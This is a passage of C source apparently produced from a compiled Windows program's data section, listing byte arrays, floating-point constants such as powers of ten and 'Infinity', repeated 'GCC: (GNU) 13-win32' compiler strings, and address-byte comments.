0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xd5, 0xb1, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x5e, 0xb2, 0xff, 0xff, 0x87, 0xb0, 0xff, 0xff, 0x24, 0xb3, 0xff, 0xff, 0xfc, 0xb2, 0xff, 0xff, 0xc1, 0xb2, 0xff, 0xff, 0xfc, 0xb0, 0xff, 0xff, 0x87, 0xb0, 0xff, 0xff, 0x70, 0xb0, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x6a, 0xb1, 0xff, 0xff, 0x1c, 0xb1, 0xff, 0xff, 0x38, 0xb1, 0xff, 0xff, 0x10, 0xb0, 0xff, 0xff, 0xcf, 0xb0, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x99, 0xb2, 0xff, 0xff, 0x70, 0xb0, 0xff, 0xff, 0x10, 0xb0, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x10, 0xb0, 0xff, 0xff, 0xa0, 0xaf, 0xff, 0xff, 0x70, 0xb0, 0xff, 0xff, 0x00};
static const char data_140009580[] = "Infinity";
static const unsigned char data_140009596[] = {0xf8, 0x3f, 0x61, 0x43, 0x6f, 0x63, 0xa7, 0x87, 0xd2, 0x3f, 0xb3, 0xc8, 0x60, 0x8b, 0x28, 0x8a, 0xc6, 0x3f, 0xfb, 0x79, 0x9f, 0x50, 0x13, 0x44, 0xd3, 0x3f, 0x04, 0xfa, 0x7d, 0x9d, 0x16, 0x2d, 0x94, 0x3c, 0x32, 0x5a, 0x47, 0x55, 0x13, 0x44, 0xd3, 0x3f, 0x00};
static const unsigned char data_140009674[] = {0x80, 0x84, 0x2e, 0x41, 0x00};
static const unsigned char data_14000967c[] = {0xd0, 0x12, 0x63, 0x41, 0x00};
static const unsigned char data_140009684[] = {0x84, 0xd7, 0x97, 0x41, 0x00};
static const unsigned char data_14000968c[] = {0x65, 0xcd, 0xcd, 0x41, 0x00};
static const unsigned char data_140009693[] = {0x20, 0x5f, 0xa0, 0x02, 0x42, 0x00};
static const unsigned char data_14000969b[] = {0xe8, 0x76, 0x48, 0x37, 0x42, 0x00};
static const unsigned char data_1400096a3[] = {0xa2, 0x94, 0x1a, 0x6d, 0x42, 0x00};
static const unsigned char data_1400096aa[] = {0x40, 0xe5, 0x9c, 0x30, 0xa2, 0x42, 0x00};
static const unsigned char data_1400096b2[] = {0x90, 0x1e, 0xc4, 0xbc, 0xd6, 0x42, 0x00};
static const unsigned char data_1400096ba[] = {0x34, 0x26, 0xf5, 0x6b, 0x0c, 0x43, 0x00};
static const unsigned char data_1400096c1[] = {0x80, 0xe0, 0x37, 0x79, 0xc3, 0x41, 0x43, 0x00};
static const unsigned char data_1400096c9[] = {0xa0, 0xd8, 0x85, 0x57, 0x34, 0x76, 0x43, 0x00};
static const unsigned char data_1400096d1[] = {0xc8, 0x4e, 0x67, 0x6d, 0xc1, 0xab, 0x43, 0x00};
static const unsigned char data_1400096d9[] = {0x3d, 0x91, 0x60, 0xe4, 0x58, 0xe1, 0x43, 0x40, 0x8c, 0xb5, 0x78, 0x1d, 0xaf, 0x15, 0x44, 0x50, 0xef, 0xe2, 0xd6, 0xe4, 0x1a, 0x4b, 0x44, 0x92, 0xd5, 0x4d, 0x06, 0xcf, 0xf0, 0x80, 0x44, 0x00};
static const unsigned char data_140009700[] = {0xbc, 0x89, 0xd8, 0x97, 0xb2, 0xd2, 0x9c, 0x3c, 0x33, 0xa7, 0xa8, 0xd5, 0x23, 0xf6, 0x49, 0x39, 0x3d, 0xa7, 0xf4, 0x44, 0xfd, 0x0f, 0xa5, 0x32, 0x9d, 0x97, 0x8c, 0xcf, 0x08, 0xba, 0x5b, 0x25, 0x43, 0x6f, 0xac, 0x64, 0x28, 0x06, 0xc8, 0x0a, 0x00};
static const unsigned char data_140009741[] = {0x80, 0xe0, 0x37, 0x79, 0xc3, 0x41, 0x43, 0x17, 0x6e, 0x05, 0xb5, 0xb5, 0xb8, 0x93, 0x46, 0xf5, 0xf9, 0x3f, 0xe9, 0x03, 0x4f, 0x38, 0x4d, 0x32, 0x1d, 0x30, 0xf9, 0x48, 0x77, 0x82, 0x5a, 0x3c, 0xbf, 0x73, 0x7f, 0xdd, 0x4f, 0x15, 0x75, 0x01, 0x00};
static const char data_140009940[] = "GCC: (GNU) 13-win32";
static const char data_140009960[] = "GCC: (GNU) 13-win32";
static const char data_140009980[] = "GCC: (GNU) 13-win32";
static const char data_1400099a0[] = "GCC: (GNU) 13-win32";
static const char data_1400099c0[] = "GCC: (GNU) 13-win32";
static const char data_1400099e0[] = "GCC: (GNU) 13-win32";
static const char data_140009a00[] = "GCC: (GNU) 13-win32";
static const char data_140009a20[] = "GCC: (GNU) 13-win32";
static const char data_140009a40[] = "GCC: (GNU) 13-win32";
static const char data_140009a60[] = "GCC: (GNU) 13-win32";
static const char data_140009a80[] = "GCC: (GNU) 13-win32";
static const char data_140009aa0[] = "GCC: (GNU) 13-win32";
static const char data_140009ac0[] = "GCC: (GNU) 13-win32";
static const char data_140009ae0[] = "GCC: (GNU) 13-win32";
static const char data_140009b00[] = "GCC: (GNU) 13-win32";
static const char data_140009b20[] = "GCC: (GNU) 13-win32";
static const char data_140009b40[] = "GCC: (GNU) 13-win32";
static const char data_140009b60[] = "GCC: (GNU) 13-win32";
static const char data_140009b80[] = "GCC: (GNU) 13-win32";
static const char data_140009ba0[] = "GCC: (GNU) 13-win32";
static const char data_140009bc0[] = "GCC: (GNU) 13-win32";
static const char data_140009be0[] = "GCC: (GNU) 13-win32";
static const char data_140009c00[] = "GCC: (GNU) 13-win32";
static const char data_140009c20[] = "GCC: (GNU) 13-win32";
static const char data_140009c40[] = "GCC: (GNU) 13-win32";
static const char data_140009c60[] = "GCC: (GNU) 13-win32";
static const char data_140009c80[] = "GCC: (GNU) 13-win32";
static const char data_140009ca0[] = "GCC: (GNU) 13-win32";
static const char data_140009cc0[] = "GCC: (GNU) 13-win32";
static const char data_140009ce0[] = "GCC: (GNU) 13-win32";
static const char data_140009d00[] = "GCC: (GNU) 13-win32";
static const char data_140009d20[] = "GCC: (GNU) 13-win32";
static const char data_140009d40[] = "GCC: (GNU) 13-win32";
static const char data_140009d60[] = "GCC: (GNU) 13-win32";
static const char data_140009d80[] = "GCC: (GNU) 13-win32";
static const char data_140009da0[] = "GCC: (GNU) 13-win32";
static const char data_140009dc0[] = "GCC: (GNU) 13-win32";
static const char data_140009de0[] = "GCC: (GNU) 13-win32";
static const char data_140009e00[] = "GCC: (GNU) 13-win32";
static const char data_140009e20[] = "GCC: (GNU) 13-win32";
/* bytes 1400090c0:a016 1400090c3:4001 1400090e1:f0 1400090e3:4001 1400090e8:08f0 1400090eb:4001 1400090f0:7cc0 1400090f3:4001 1400090f8:38e0 1400090fb:4001 140009406:4e614e 14000940a:496e66 */
/* bytes 140009589:4e614e 14000958d:30 1400095c6:f03f 1400095ce:2440 1400095d6:0840 1400095de:1c40 1400095e6:1440 1400095f7:80 140009606:e03f 140009620:05 140009624:19 140009628:7d */
/* bytes 140009646:f03f 14000964e:2440 140009656:5940 14000965d:408f40 140009665:88c340 14000966d:6af840 14000976c:02 140009774:01 140009780:2080 140009783:4001 140009790:3080 140009793:4001 */
/* bytes 1400097a0:207c 1400097a3:4001 1400097b0:409e 1400097b3:4001 1400097c0:409e 1400097c3:4001 1400097d0:c090 1400097d3:4001 1400097e3:4001 1400097f0:a8d2 1400097f3:4001 140009800:d8d2 */
/* bytes 140009803:4001 140009810:e8d2 140009813:4001 140009820:90c0 140009823:4001 140009830:78c0 140009833:4001 140009840:74c0 140009843:4001 140009850:70c0 140009853:4001 140009860:d0c0 */
/* bytes 140009863:4001 140009870:40c0 140009873:4001 140009880:48c0 140009883:4001 140009890:4096 140009893:4001 1400098a1:e0 1400098a3:4001 1400098b0:10e0 1400098b3:4001 1400098c0:18e0 */
/* bytes 1400098c3:4001 1400098d0:28e0 1400098d3:4001 1400098e0:80c0 1400098e3:4001 1400098f0:50c0 1400098f3:4001 140009900:c0c0 140009903:4001 140009910:e01d 140009913:4001 140009920:4017 */
/* bytes 140009923:4001 140009930:60c0 140009933:4001 */
